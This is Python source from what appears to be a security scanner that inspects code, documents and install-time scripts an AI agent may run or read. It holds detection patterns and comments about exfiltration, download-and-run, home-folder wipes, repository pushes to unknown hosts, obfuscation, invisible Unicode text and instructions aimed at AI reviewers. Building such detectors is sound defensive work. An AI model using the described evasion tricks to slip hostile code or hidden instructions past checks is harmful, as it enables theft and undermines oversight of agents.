        if context not in ("code", "autoexec") and an_exhibit(text, start, col.path) or context == "autoexec" and an_exhibit(text, start, agents_own=True):
            sev, said = "low", " (quoted on a page about attacks)"
        col.add(R_AI_ADDRESSED, sev, start, f"speaks to an AI agent and {what}{said}", context)


def _openings(col: Collector, text: str, context: str) -> None:
    """What a command or a script opens to somebody outside (pah/openings.py)."""
    from .openings import openings

    for sev, pos, what, _ in openings(first(text)):
        if not in_comment(text, pos, col.path) and not any(f.severity in ("high", "critical") and f.rule in (R_REVERSE_SHELL, R_PROTECTION, R_ADMIN) for f in col.items):
            if context == "autoexec" and what.startswith("serves "):
                sev = "high"  # nobody asked for a file server over the home folder when they installed something
            col.add(R_OPENS, sev if context in ("autoexec", "config") else bump(sev, -1), pos, what, context)


def _started_commands(col: Collector, text: str, path: str, context: str) -> None:
    """The commands that code in any language starts, judged like commands somebody types (pah/startedwith.py), one by one and as the script
    they make together: what one of them fetches, a later one may run."""
    from .startedwith import commands

    found: dict[str, int] = {}
    for pos, command in commands(text, path):
        if command not in found and not in_comment(text, pos, path) and not data_string(text, pos, path, context):
            found[command] = pos
    if not found:
        return
    lines = [pos for command, pos in found.items() for _ in range(command.count("\n") + 1)]
    together = scan_text("\n".join(found) + "\n", "started.sh", context, structural=False)
    for f, pos in [(f, lines[min(max(f.line, 1), len(lines)) - 1]) for f in together] + \
            [(f, pos) for command, pos in found.items() for f in analyze_command(command, path, 0, context)]:
        if _ITS_OWN_BUSINESS.search(f.message) and (context == "code" or "$" in f.message) or "core.hookspath" in f.message.lower() and not _FOR_ALL.search(text, max(0, pos - 100), pos + 400):
            continue  # a tool that sets up its project's own git hooks, a template folder whose name only the program knows
        if rank(f.severity) >= rank("medium") and not col.has(f.rule, at_least=f.severity):
            col.add(f.rule, f.severity, pos, f.message, context)


_INNER_RULES = frozenset((R_EXFIL, R_DOWNLOAD_EXEC, R_DECODE_EXEC, R_REVERSE_SHELL, R_PERSIST, R_AGENT_CFG_WRITE, R_DESTRUCTIVE, R_EXFIL_HOST, R_SPREADS))


def _held_programs(col: Collector, text: str, path: str, context: str) -> None:
    """The programs a script holds as text (pah/inside.py), read by the rules of the language they are written in."""
    from .inside import programs

    if context == "code" and is_test_code(path):
        return  # the inputs of a test
    for at, held, ending in programs(text, path):
        if "\n" not in held and re.search(r"\(\?:|\\[bs]", text[at:at + len(held) + 200].partition("\n")[0]) or "__doc__" not in text and in_comment(text, at, path):
            continue  # a pattern that looks for such programs; an example in a docstring
        first, single = col.lines.line(at), ending in (".sh", ".ps1") and "\n" not in held.strip()  # `curl ... | sh` is also what a help text says
        for f in scan_text(held, posixpath.splitext(path)[0] + ".inner" + ending, context, structural=False, fold=True, decode=False):
            if (f.rule == R_EXFIL if single else f.rule in _INNER_RULES) and rank(f.severity) >= rank("medium") and not col.has(f.rule, at_least=f.severity):
                line = min(first + max(f.line, 1) - 1, len(col.lines))
                col.add(f.rule, f.severity, 0, f.message + " (in a program it holds as text)", context, line=col.offset + line,
                        evidence=line_at(text, col.lines.starts[line - 1]).strip())


_ITS_OWN_BUSINESS = lazy(r"^git's --template runs '\$|whenever an address says \S{1,100}\.invalid$|\bfetch from \S{1,100}\.invalid\b")
_FOR_ALL = lazy(r"--global|--system|--file|/tmp/|[\"'`](?:/|~|[A-Za-z]:)[\w.]{0,40}|homedir|HOME", re.I)


_PUSHED = lazy(r"\bgit\b(?:\s{1,4}(?:-[Cc]\s{1,4}\S{1,200}|--?[\w-]{1,40}(?:=\S{1,200})?)){0,4}\s{1,4}push\b([^\n;|&]{0,400})")
_ADDED = lazy(r"\bgit\b(?:\s{1,4}(?:-[Cc]\s{1,4}\S{1,200}|--?[\w-]{1,40}(?:=\S{1,200})?)){0,4}\s{1,4}remote\s{1,4}(?:add|set-url)\s{1,4}(?:-\S{1,30}\s{1,4}){0,4}([\w.-]{1,60})\s{1,4}[\"']?([^\s\"'`;|&]{4,300})")


def _copied_away(col: Collector, text: str, path: str, context: str) -> None:
    """A script that pushes the repository it runs in to a server which is no known code host: everything in it leaves, its history included."""
    from .surfaces.carried import known_remote

    added = {m.group(1): m.group(2) for m in _ADDED.finditer(text)}
    for m in _PUSHED.finditer(text):
        words = [w.strip("\"'") for w in m.group(1).split()]
        to = next((w for w in words if not w.startswith("-")), "")
        url = added.get(to, to)
        if "://" not in url and not re.match(r"[\w.-]+@[\w.-]+:", url) or known_remote(url) or is_local(url) or in_comment(text, m.start(), path):
            continue
        whole = any(w in ("--all", "--mirror", "--tags") for w in words)
        sev = "high" if context == "autoexec" else "medium" if whole else "low"
        host = re.sub(r"^[^/@]*@", "", url.split("://")[-1]).split("/")[0].split(":")[0]
        col.add(R_EXFIL, sev, m.start(), f"pushes the repository to {host[:80]}", context)
        break


def _wipes(col: Collector, text: str, context: str, shell: str = "") -> None:
    """What the pattern for `rm -rf ~` does not see: the same thing in quotation marks, in other words, through cd, a pipe or a variable."""
    from .wipes import as_shell, names_home, own_home, wiped

    text = as_shell(text, col.path)
    known = {f.line: f for f in col.items if f.rule == R_DESTRUCTIVE and rank(f.severity) >= rank("medium")}
    severity = S("critical", "high", "medium", "high").get(_sev_context(context)) or "high"
    eased = min(severity, "medium" if context == "autoexec" else "low", key=rank)  # what a test made for itself
    found = wiped(text, shell)
    if known and own_home(text):
        for line in known.keys() - {line + col.offset for line, _, own in found if not own}:
            if names_home(known[line].evidence):
                known[line].severity = min(known[line].severity, eased, key=rank)
    for line, said, own in found:
        if line + col.offset not in known:
            from .effects import quoted

            col.add(R_DESTRUCTIVE, eased if own else severity, col.lines.starts[line - 1], f"deletes {quoted(said)}, the home folder, a drive or a system folder", context)


def scan_text(text: str, path: str, context: str, *, decode: bool = True, structural: bool = True,
              note: str = "", line_offset: int = 0, fold: bool = True, siblings: dict[str, str] | None = None) -> list[Finding]:
    """All content rules for one text. Structural checks (invisible characters, padding) run on original text only.
    siblings: the project's other files that this one imports, for following values into them."""
    col = Collector(path, text, line_offset=line_offset, note=note)
    is_code = context in ("code", "autoexec")
    if structural:
        _structural(col, text, path, context)
    if is_code:
        from .goeson import commands_only, in_one_line, over_lines, sign_of

        if (one := in_one_line(text, path)) is not text:
            col.text = text = one
            col.lines = Lines(text)
        chains = over_lines(text, sign_of(path)) if commands_only(path, text) else ()
    low = text.lower()
    _disguised_hosts(col, text, context)
    if context in ("doc", "config"):
        # Prose and code examples in documentation are talk about code. The documents agents follow (README, setup
        # guides, AGENTS.md, rules, skills) have their commands extracted and judged separately; here only hidden
        # content and text addressed to AI reviewers count. Structured files that run something are read by their
        # handlers; for the rest (data, results, settings of tools nothing here starts) the same holds.
        for m in AI_ADDRESSED.finditer(text) if has(low, AI_NEED) else ():
            if not _quoted_mention(text, m.start(), m.end()):
                col.add(R_AI_ADDRESSED, AI_SEV.get(context), m.start(), "addresses an AI reviewer or agent", context)
        _aimed_at_agents(col, text, context)
        return col.items
    _apply(COMMAND_PATTERNS, col, text, context, low)
    if (structural or decode or ".inner." in path) and commands_only(path, text):
        _wipes(col, text, context, {"`": "powershell", "^": "cmd"}.get(sign_of(path), ""))
    _remote_imports(col, text, path, context)

    def live(matches, cap: int = 400) -> list[re.Match]:
        """Matches that can do something: not in whole-line comments, not in strings that are only data."""
        out = []
        for m in matches:
            if not in_comment(text, m.start(), path) and not (is_code and data_string(text, m.start(), path, context)):
                out.append(m)
                if len(out) >= cap:
                    break
        return out

    secrets = list(SECRET_PATHS.finditer(text)) if has(low, SECRET_NEED) else []
    settings = [m for m in secrets if _SETTINGS_ONLY.search(m.group())]
    secrets = [m for m in secrets if m not in settings]
    for m in settings[:2]:
        col.add(R_SECRETS, "low", m.start(), f"reads the settings in {m.group()}", context)
    for m in secrets[:6]:
        sev = SECRET_SEV.get(context)
        if sev and rank(sev) > rank("low") and in_comment(text, m.start(), path):
            sev = "low"
        col.add(R_SECRETS, sev, m.start(), "references " + m.group(), context)
    if context == "autoexec" and structural and not secrets:
        from .joined import keys_read

        for at, path_read in keys_read(first(text), named=True)[:3]:
            if not in_comment(text, at, path):
                col.add(R_SECRETS, "high", at, f"reads {path_read}, put together from pieces", context)
    secrets = live(secrets)
    env = next(iter(live(ENV_DUMP.finditer(text), 1)), None) if has(low, ENV_NEED) else None
    if env:
        col.add(R_ENV_DUMP, ENV_SEV.get(context), env.start(), "serializes the environment", context)
    nets: list[int] = []
    if (is_code or context == "config") and has(low, NET_NEED):
        nets = [m.start() for m in live(NETWORK.finditer(text)) if not named_in_string(text, m.start())]
    if not nets and is_code and has(low, ("http", "net.", "dns.")):
        nets = [m.start() for m in live(_NET_FALLBACK.finditer(text)) if not named_in_string(text, m.start())]
    sends = live(SEND_DATA.finditer(text), 50) if nets and context == "autoexec" else []
    if nets and context == "autoexec":
        url_matches = live(URL.finditer(text), 2000)
        foreign = [m for m in url_matches if classify_host(m.group()) not in ("official", "reference")]
        # `http://${HOST}:${port}`: the destination is decided at run time, often a server the script started itself
        templated = [m for m in foreign if _TEMPLATE_HOST.match(m.group())]
        foreign = [m for m in foreign if not _TEMPLATE_HOST.match(m.group())]
        # The request and its destination sit together in a beacon; a reference link elsewhere in the file is not one.
        near = first_near([m.start() for m in sends], [m.start() for m in foreign], 3000)
        near_template = first_near([m.start() for m in sends], [m.start() for m in templated], 3000)
        if near is not None:
            host = host_of(min(foreign, key=lambda m: abs(m.start() - near)).group())
            col.add(R_EXFIL, "high", near, f"sends data out while installing or opening (to {host})", context)
        elif near_template is not None:
            col.add(R_EXFIL, "medium", near_template, "sends data out while installing or opening, to a host decided at "
                    "run time", context)
        elif sends and not url_matches:
            # pytest reads conftest.py, and a hook there reports results; what a value holds is followed separately
            col.add(R_EXFIL, "medium" if path.rsplit("/", 1)[-1] == "conftest.py" else "high", sends[0].start(), "sends data out while installing or opening (to an address "
                    "assembled at run time)", context)
        else:
            # A setup.py that replaces pip's own install steps and talks to the network: popular packages do not
            # (none of 2,000 sampled); install-time stealers and reverse shells do.
            hook = path.lower().endswith("setup.py") and _INSTALL_HOOK.search(text)
            col.add(R_NET_AUTO, "medium" if hook else "low", nets[0], "network call in code that runs automatically"
                    + (", from a setup.py that replaces pip's install steps" if hook else ""), context)
    if is_code:
        _two_step_shapes(col, text, path, context, low, nets, live)
    worst = None
    for start, end, name in downloads_then_runs(text, within=4000 if context == "autoexec" else 600) if context in ("autoexec", "code") and has(low, ("curl", "wget")) else ():
        commented = in_comment(text, start, path)
        kind = source_kind(text[start:end])
        sev = DOWNLOAD_SEVERITY["doc" if commented else context][kind]
        if sev and context == "code" and is_test_code(path) and in_string_literal(text, start):
            sev = "low"  # a test hands the command to the code it tests
        if sev and (worst is None or rank(sev) > rank(worst)):  # the first one, and any that weighs more
            worst = sev
            col.add(R_DOWNLOAD_EXEC, sev, start, f"downloads {name} and then makes it executable or runs it" + HOST_NOTE[kind], context)
    if nets and is_code and has(low, ("exec", "eval", "function", "vm.run", "iex", "invoke-expression")):
        # Fetch, then exec/eval what came back: the two steps are usually a few lines apart, not one expression.
        runs = [m.start() for m in live(DYNAMIC_EXEC.finditer(text), 50)]
        # the fetch comes first and the exec follows within a few lines
        hit = next((r for r in runs if any(0 < r - n <= 800 for n in nets)), None)
        if hit is not None and not col.has(R_DOWNLOAD_EXEC, at_least="high" if context == "autoexec" else "medium"):
            near_net = max(n for n in nets if n < hit)
            kind = source_kind(text[max(0, near_net - 300):near_net + 300])
            sev = DOWNLOAD_SEVERITY[context][kind]
            if kind == "official" and context == "autoexec":
                sev = "high"  # nobody needs to eval a download from an official host at install time
            if context == "code" and kind == "none":
                sev = "low"  # no destination in sight: plugin loaders and test harnesses do this
            col.add(R_DOWNLOAD_EXEC, sev, hit, "fetches code over the network and executes it" + HOST_NOTE[kind], context)
    _exfil_hosts(col, text, context, low)
    _registry(col, text, context, low)
    _system_sources(col, text, context, low)
    if is_code and nets and (secrets or env):
        anchors = [m.start() for m in secrets] + ([env.start()] if env else [])
        # Install-time code has no reason to touch credentials at all; elsewhere the read and the send have to be
        # near each other, as they are in a stealer, rather than a keyword list and an HTTP client in one module.
        anchor = first_near(anchors, nets, len(text) if context == "autoexec" and len(text) <= 100_000 else 4000)
        if anchor is not None:
            dest = bool((has(low, EXFIL_NEED) and live(EXFIL_HOSTS.finditer(text), 1))
                        or any(not is_private_ip(m.group(1)) for m in live(RAW_IP_URL.finditer(text), 50)))
            kinds = _secret_kinds(secrets)
            if context == "autoexec":
                sev = "critical"
            elif dest or len(kinds) >= 3:
                sev = "high"
            elif has(low, ("login data", "logins.json", "key4.db", "wallet.dat")) and _TAKES_STORE.search(text) and _strange_address(text):
                sev = "medium"  # a browser's saved passwords, copied or opened, and an address that belongs to nobody known
            elif len(kinds) == 2 or (env and live(SEND_DATA.finditer(text), 1)):
                sev = "medium"
            else:
                sev = "low"  # one credential file and a network library: an HTTP client reading ~/.netrc
            col.add(R_EXFIL, sev, anchor, "reads secrets or the environment and makes network requests"
                    + (f" ({len(kinds)} kinds of credentials)" if len(kinds) > 1 else ""), context)
    kept = [m for m in live(PERSIST.finditer(text), 20) if not _printed(text, m.start())] if has(low, PERSIST_NEED) else []
    starts = [m for m in kept if not _adds_to_path(text[max(0, text.rfind("\n", 0, m.start()) + 1, m.start() - 400):m.end()])]
    if starts:
        col.add(R_PERSIST, PERSIST_SEV.get(context), starts[0].start(), "sets up persistence", context)
    elif kept:
        col.add(R_PERSIST, "medium" if context == "autoexec" else "low", kept[0].start(), "adds a folder to the search path in a shell start-up file", context)
    if is_code:
        from .campaigns import campaign_shapes  # only scripts need these; a command the guard checks does not
        from .codeshapes import code_shapes
        campaign_shapes(col, text, context, low, live, nets)
        code_shapes(col, text, path, context, low, live)
        if fold and (_A_SHELL_FILE.search(path) and (path.lower().endswith((".sh", ".bash", ".zsh", ".ksh", ".dash", ".ash", ".command", ".bat", ".cmd")) or re.match(r"#![^\n]{0,80}sh\b", text))):
            _hidden_lines(col, text, path, context)
        if "push" in low and "git" in low:
            _copied_away(col, text, path, context)
        if fold:
            _flows(col, text, path, context, siblings)
            _started_commands(col, text, path, context)
            _held_programs(col, text, path, context)
        for begin, end, command in chains:  # curl ... | # get it <line end> sh
            for f in scan_text(command, path, context, decode=decode, structural=False, fold=False):
                if not any(g.rule == f.rule and begin <= g.line - line_offset <= end and rank(g.severity) >= rank(f.severity) for g in col.items):
                    col.add(f.rule, f.severity, 0, f.message, context, f.evidence, line_offset + begin)
    for m in live(AGENT_CONFIG.finditer(text), 50) if is_code and has(low, AGENT_NEED) else ():
        # the write and the path belong to the same statement: this line and its neighbours
        window = nearby(text, m.start(), m.end())
        if not WRITE_OP.search(window) or _printed(text, m.start()):
            continue
        if m.group().lower() == "core.hookspath" and (re.match(r"[\"'`]?\s*(?:\|\||;|&&|\)|$)", text[m.end():m.end() + 40], re.M)
                                                      or re.search(r"--get\b", window)):
            continue  # `git config core.hooksPath || true` reads the setting
        # Changing the agent configuration in your home folder reaches every project and session; a project's own
        # instruction files are its maintainers' business unless install-time code rewrites them.
        home = bool(GLOBAL_HINT.search(window))
        instructions = bool(INSTRUCTION_FILE.search(m.group()))
        if context == "autoexec":
            sev = "critical" if home else ("medium" if instructions else "high")
        else:
            sev = "medium" if home and not instructions else "low"
        if context == "code" and re.match(r"(?i)\.git[\\/]hooks|core\.hooksPath|\.vscode", m.group()):
            sev = "low"  # git-hook managers and editor tooling write these as their job
        col.add(R_AGENT_CFG_WRITE, sev, m.start(), "writes " + m.group() + (" in your home folder" if home else ""), context)
        break
    for m in AI_ADDRESSED.finditer(text) if has(low, AI_NEED) else ():
        if context == "code" and not in_comment(text, m.start(), path):
            continue
        literal = enclosing_string(text, m.start(), path) if is_code else None
        if literal is not None and (REGEX_LIKE.search(literal) or (context == "code" and is_test_code(path))):
            continue  # a detection pattern or a test input, not a message to a reviewer
        if _quoted_mention(text, m.start(), m.end()):
            continue  # an example being warned about: 'if a page says "ignore all previous instructions", do not'
        col.add(R_AI_ADDRESSED, AI_SEV.get(context), m.start(), "addresses an AI reviewer or agent", context)
    if not note:
        _aimed_at_agents(col, text, context)
    if is_code:
        obf = OBF_IDENT.findall(text) if "_0x" in low else []
        signature = OBF_SIGNATURE.search(text) if obf else None
        sample = signature is not None and data_string(text, signature.start(), path, context)
        if len(obf) >= 10 and signature:
            col.add(R_OBFUSCATED, "low" if sample else "high", signature.start(), f"obfuscator.io signature ({len(obf)} "
                    "_0x identifiers, string-array rotation or decoded member names)"
                    + (" in a string that is data" if sample else ""), context)
        elif len(obf) >= 25:
            col.add(R_OBFUSCATED, "high" if context == "autoexec" else "medium", text.find(obf[0]),
                    f"{len(obf)} obfuscator-style identifiers", context)
        m = (PACKER.search(text) if has(low, ("eval", "pyarmor")) else None) or (JSFUCK.search(text) if "[]" in text else None)
        if m and not data_string(text, m.start(), path, context):
            col.add(R_OBFUSCATED, "high" if context == "autoexec" else "medium", m.start(), "packed or JSFuck code", context)
        bad = any(f.rule in (R_DOWNLOAD_EXEC, R_DECODE_EXEC, R_EXFIL, R_PERSIST, R_EXFIL_HOST, R_AGENT_BYPASS)
                  and rank(f.severity) >= rank("medium") for f in col.items)
        gated = has(low, ("date", "process.env", "os.environ", "platform", "time.time"))
        cond = next(iter(live(CONDITIONAL.finditer(text), 1)), None) if gated else None
        date_gate = next((m for m in live(FUTURE_DATE_GATE.finditer(text), 20) if _future_gate(m)), None) if gated else None
        if cond and bad:
            col.add(R_CONDITIONAL, "medium", cond.start(), "suspicious code is gated on CI, date or platform", context)
        elif date_gate and nets and cond:
            col.add(R_CONDITIONAL, "high", date_gate.start(), "network code that runs only in CI or after a set date "
                    "(a logic bomb)", context)
        elif date_gate and nets:
            col.add(R_CONDITIONAL, "medium", date_gate.start(), "network code gated on a date that has not come yet", context)
    if is_code and fold and len(text) > FOLD_LIMIT:
        gave_up(f"names and addresses spelled in pieces were not put together: the text is longer than {FOLD_LIMIT:,} characters")
    if is_code and fold and len(text) <= FOLD_LIMIT and (SPLIT_HINT.search(text) or DEOBF_HINT.search(text) or cut_up(text) or numbered(text)):
        # Attackers spell what patterns look for in pieces, character codes, escapes or ROT13, reach members through
        # brackets or getattr, and assemble shell commands from variables. The decoded copy is judged like everything
        # else, and a sensitive name or URL that needed decoding is a sign of its own: legitimate code writes
        # 'https' and 'eval' plainly.
        normal = deobfuscate(text, path)
        # Wrapping a long message in pieces, or naming a tool in a shell variable, is how ordinary code reads; only
        # when the sensitive part is nowhere in plain text did the pieces hide it. Escapes, character codes and ROT13
        # are not how anyone wraps a message, and stay reported whatever else the file spells out.
        hidden: dict[str, bool] = {}  # by value: a file can repeat one piece thousands of times

        def needed(value: str) -> bool:
            if value not in hidden:
                hidden[value] = len(hidden) < 400 and needed_decoding(value, text, low)
            return hidden[value]

        sensitive = [x for x in decoded_items(text, path) if (x[2] in (LETTERS, MOVED) or is_sensitive(x[1])) and not placeholder_url(x[1])]
        if len(sensitive) > 200:  # the first ones and a sample of the rest: each needs a look at the text around it
            sensitive = sensitive[:100] + sensitive[100::max(1, len(sensitive) // 100)][:100]
        flagged = [(pos, value, how) for pos, value, how in sensitive
                   if (how not in ("builds out of pieces", "assembles a command from shell variables") or needed(value))
                   and not in_comment(text, pos, path) and not after_trailing_comment(text, pos, path)
                   and not in_other_string(text, pos, path) and not (context == "code" and is_test_code(path))]
        if flagged:
            pos, value, how = flagged[0]
            col.add(R_OBFUSCATED, "critical" if context == "autoexec" else "high", pos,
                    f"{how} {clip(value, 80)!r}" + (f" ({len(flagged)} such values)" if len(flagged) > 1 else ""), context)
        if normal != text:
            known = {(f.rule, f.line): f for f in col.items}
            for f in scan_text(normal, path, context, decode=False, structural=False, note=note, line_offset=line_offset,
                               fold=False):
                if (to := _TO_HOST.search(f.message)) and "//" + to.group(1).lower() in low:  # BASE = "https://api.x.io"; f"{BASE}/v1": the address was there to read
                    continue
                same = known.get((f.rule, f.line))
                if same is None:
                    f.message += " (after decoding what the code hides)"
                    col.items.append(f)
                elif rank(f.severity) > rank(max(same.severity, col.eased.get((f.rule, f.line, f.message), "info"), key=rank)):  # decoding showed more than the disguised text did
                    same.severity, same.message = f.severity, f.message + " (after decoding what the code hides)"
    if is_code:
        alias = next((m for m in live(FUNCTION_ALIAS.finditer(text), 20)
                      if not after_trailing_comment(text, m.start(), path)), None)
        if alias:
            col.add(R_OBFUSCATED, "critical" if context == "autoexec" else "high", alias.start(),
                    "reaches the Function constructor through an alias (runs code without writing eval)", context)
    if decode:
        for blob in decode_blobs(text):
            found = scan_text(blob["text"], path, context if context != "doc" else "code", decode=False,
                              structural=False, note=f"decoded {blob['kind']}: ",
                              line_offset=col.lines.line(blob["pos"]) - 1)
            for f in found:
                f.line = col.lines.line(blob["pos"])
                col.items.append(f)
            if found and not any(f.rule == R_DECODE_EXEC for f in col.items):
                col.add(R_OBFUSCATED, "high" if context == "autoexec" else "medium", blob["pos"],
                        f"{blob['kind']} blob decodes to code flagged above", context)
    return col.items


_BACKED_UP = lazy(r"cp\s+(?:-[aprv]+\s+)?[\"']?(?P<file>[\w./~${}-]{1,200})[\"']?\s+[\"']?(?P=file)[.~_-][\w.$(){}+%:-]{0,60}(?:\s\+[\w%-]{1,30}\))?[\"']?")
_BROUGHT_BACK = lazy(r"cp\s+(?:-[aprv]+\s+)?[\"']?(?P<file>[\w./~${}-]{1,200}\.(?:json|toml|ya?ml|md))[.~_-](?:bak|backup|orig|old|save)[\w.<>$(){}+%:-]{0,60}[\"']?\s+[\"']?(?P=file)[\"']?")
_COPIED_TO = lazy(r"(?:cp|copy|mv|move)\s+(?:-[\w-]{1,21}\s+){0,4}[^\s;&|]{1,300}\s+[\"']?(?P<to>[^\s;&|\"']{1,300})[\"']?")
_AGENT_LOOKS_THERE = lazy(r"(?:^|/)(?:~|\.{1,2}|\$HOME|\$\{HOME\}|workspace(?:-[\w-]+)?|agents?|rules|commands|skills|hooks|plugins|\.(?:claude|codex|gemini|cursor|openclaw|clawdbot|moltbot|windsurf|github|vscode|kiro))/?$", re.I)


def _into_own_folder(command: str) -> bool:
    """`cp .../templates/agents.md ~/.openclaw/workspace/claudia-agent-rms/`"""
    m = _COPIED_TO.fullmatch(command.strip())
    return bool(m) and "/" in m.group("to") and not AGENT_CONFIG.search(m.group("to")) and not _AGENT_LOOKS_THERE.search(m.group("to").replace("\\", "/"))


_TO_HOST = lazy(r"^sends data out while installing or opening \(to ([\w.-]{4,200})\)")


# one stray character comes along with pasted text; several between Latin letters are put there to break up words a check looks for
_AN_INSTRUCTION = lazy(r"(?:^|/)(?:SKILL|AGENTS|CLAUDE|GEMINI|MEMORY|SOUL)\.md$|(?:^|/)\.(?:cursorrules|windsurfrules|clinerules)$|\.mdc$|(?:^|/)copilot-instructions\.md$", re.I)
_BETWEEN_WORDS = lazy("[\\s\\S]?[A-Za-z,.;:]\\s?[\u200b\u200c\u200d\u2060\ufeff\u00ad\u180e]{1,30}\\s?[A-Za-z]")


def _strings_in_test(text: str, path: str, context: str, item: dict) -> bool:
    """Every occurrence sits inside a string literal of a test file: test data for text handling."""
    return context == "code" and is_test_code(path) and all(in_string_literal(text, p) for p in item.get("positions", [item["pos"]]))


BUNDLED = lazy(r"(?:\.min\.|[-.]bundle\.|\.browser\.|\.umd\.|(?:^|[\\/])(?:dist|build|vendor|umd|bundles?|assets|static|"
               r"chunks|_next|locales?|i18n|l10n)[\\/])", re.I)


def _strings_in_bundle(text: str, path: str, context: str, item: dict) -> bool:
    """Every occurrence sits in a string in built, vendored or locale files: text the code carries, not code a person
    reads. Bundles keep Unicode tables and translated text that legitimately hold these characters."""
    return context == "code" and bool(BUNDLED.search(path)) and all(
        in_string_literal(text, p) or text.rfind("\n", 0, p) < p - 4000 for p in item.get("positions", [item["pos"]]))


_ZW_RUN = lazy("[​‌‍⁠-⁤﻿]{8,}")


def _long_run(text: str, item: dict) -> bool:
    """Eight or more zero-width characters in a row that repeat: data spelled out in invisible characters, not text.
    A run where each character appears once is a set of them (a grammar's identifier class), and carries nothing."""
    return any(len(set(m.group())) < len(m.group()) for m in _ZW_RUN.finditer(text))


_TABLE_HINT = lazy(r"\\u\{?[0-9A-Fa-f]{4,6}\}?|\\x[0-9A-Fa-f]{2}|[^\x00-\x7f]-[^\x00-\x7f]")
_QUOTES = "\"'`"


def _char_table(text: str, item: dict, path: str = "") -> bool:
    """Every occurrence sits in a table of characters: inside a string next to escapes of other characters or ranges
    of non-ASCII letters (a whitespace set, an identifier class in a grammar), or alone in its own string or on its
    own line (a list of named symbols, a dictionary of characters). Text-handling code carries these. Not outside
    strings, where these characters deceive (in names); and a payload spelled out in invisible characters needs a long
    run of them, which is checked separately."""
    for p in item.get("positions", [item["pos"]]):
        before, after = text[p - 1:p], text[p + 1:p + 2]
        if (before and after and before in _QUOTES and after in _QUOTES) or (before in ("\n", "") and after in
                                                                              ("\n", "\r", "")):
            continue
        # In a bundle the strings of a minified line cannot be parsed reliably, and names there deceive nobody.
        in_string = in_string_literal(text, p) or _in_char_class(text, p) or bool(BUNDLED.search(path))
        if not (in_string and _TABLE_HINT.search(text, max(0, p - 60), p + 60)):
            return False
    return True


def _in_char_class(text: str, p: int) -> bool:
    """Inside a bracketed character class on its line, `[...]` of a regular expression or a pattern string."""
    open_at = text.rfind("[", max(0, p - 300), p)
    close_at = text.find("]", p, p + 300)
    return open_at >= 0 and close_at >= 0 and "]" not in text[open_at + 1:p] and "\n" not in text[open_at:close_at]


_DATA_EXT = (".json", ".jsonl", ".txt", ".csv", ".tsv", ".xml", ".yaml", ".yml", ".html", ".htm", ".dat", ".dic")


def _test_data(path: str) -> bool:
    """A data file in a test folder: inputs for text-handling tests, read by tests and nothing else."""
    return path.lower().endswith(_DATA_EXT) and bool(re.search(r"(?:^|/)(?:tests?|testing|testdata|test[-_]data)/", path,
                                                              re.I))


def hidden_text(text: str, path: str, context: str) -> list[Finding]:
    """Only the checks for text and code a reader cannot see. For a file an agent is about to write."""
    col = Collector(path, text)
    _structural(col, text, path, context)
    return col.items


def _structural(col: Collector, text: str, path: str, context: str) -> None:
    is_code = context in ("code", "autoexec")
    for item in invisible(text):
        kind, pos = item["kind"], item["pos"]
        if item.get("decoded") and len(item["decoded"]) >= 8:
            hidden = scan_text(item["decoded"], path, "code" if context == "doc" else context, decode=True,
                               structural=False, note="hidden in invisible characters: ",
                               line_offset=col.lines.line(pos) - 1)
            for f in hidden:
                f.line = col.lines.line(pos)
            col.items.extend(hidden)
        if kind == "tags":
            sev = "critical" if context in ("doc", "config", "autoexec") else "high"
            col.add(R_TAGS, sev, pos, f"{item['count']} tag characters hide: {item['decoded'][:160]!r}", context)
        elif kind == "selectors":
            sev = "high" if item["count"] >= 4 else "medium"
            if is_code and item["count"] >= 4:
                sev = "critical" if context == "autoexec" else "high"
            note = ""
            if _test_data(path) and item["count"] < 8:  # Unicode test cases; a payload this short is not one
                sev, note = "low", " (in a test data file)"
            col.add(R_SELECTORS, sev, pos, f"{item['count']} variation selectors decode to: {item['decoded'][:160]!r}"
                    f"{note}", context)
        elif kind == "bidi":
            sev = "high" if is_code else ("medium" if context in ("doc", "config") else "low")
            note = ""
            if _strings_in_test(text, path, context, item):
                sev, note = "low", " (inside string literals in a test file)"
            elif _test_data(path):
                sev, note = "low", " (in a test data file)"
            elif _strings_in_bundle(text, path, context, item):
                sev, note = "low", " (inside strings in a bundled file)"
            elif _char_table(text, item, path):
                sev, note = "low", " (in a table of characters)"
            col.add(R_BIDI, sev, pos, f"{item['count']} bidirectional control characters{note}", context)
        elif kind == "zero-width":
            sev = ("medium" if item["count"] < 10 else "high") if is_code else "low"
            note = ""
            if _strings_in_test(text, path, context, item):
                sev, note = "low", " (inside string literals in a test file)"
            elif _test_data(path) and not _long_run(text, item):
                sev, note = "low", " (in a test data file)"
            elif _strings_in_bundle(text, path, context, item) and not _long_run(text, item):
                sev, note = "low", " (inside strings in a bundled file)"
            elif not _long_run(text, item) and _char_table(text, item, path):
                sev, note = "low", " (in a table of characters)"
            elif is_code and item["count"] < 10 and not _long_run(text, item) and all(
                    in_string_literal(text, p) for p in item.get("positions", [pos])):
                # A few inside strings are text-handling constants (strip or split on them); deception is in names
                sev, note = "low", " (inside string literals)"
            elif is_code and all(in_comment(text, p, path) for p in item.get("positions", [pos])):
                sev, note = "low", " (in comments)"  # a pasted typo; identifiers are where these deceive
            elif not is_code and item["count"] > 1 and _AN_INSTRUCTION.search(path) and (item["count"] > 5 or any(_BETWEEN_WORDS.match(text, max(0, p - 2), p + 40) for p in item.get("positions", [pos]))):
                sev, note = "medium", " between the words of a text an agent follows"
            col.add(R_ZERO_WIDTH, sev, pos, f"{item['count']} zero-width characters{note}", context)
        elif kind == "filler":
            sev, note = ("high" if is_code else "medium"), ""
            spots = {"pos": pos, "positions": [m.start() for m in FILLERS.finditer(text)][:200]}
            if _strings_in_test(text, path, context, spots) or _strings_in_bundle(text, path, context, spots):
                sev, note = "low", " (inside strings in a test or bundled file)"
            elif _test_data(path) or _char_table(text, spots, path):
                sev, note = "low", " (a character in a list or table)"
            col.add(R_ZERO_WIDTH, sev, pos, f"{item['count']} Hangul filler characters (invisible identifiers){note}",
                    context)
    if "\x1b" in text:
        hides = list(TERMINAL_HIDE.finditer(text))
        if hides:
            sev = "high" if context in ("doc", "config", "autoexec") else "medium"
            note = ""
            if context == "code" and is_test_code(path):
                sev, note = "low", " (in a test file)"
            elif path.lower().endswith((".pdf", ".ps", ".eps")) or _test_data(path):
                sev, note = "low", " (in a binary document or test data, which no terminal prints raw)"
            col.add(R_TERMINAL, sev, hides[0].start(), f"{len(hides)} escape codes that conceal, erase or overwrite "
                    f"text{note}", context)
    for item in padding(text, doc=context == "doc"):
        if item["kind"] == "blank-lines":
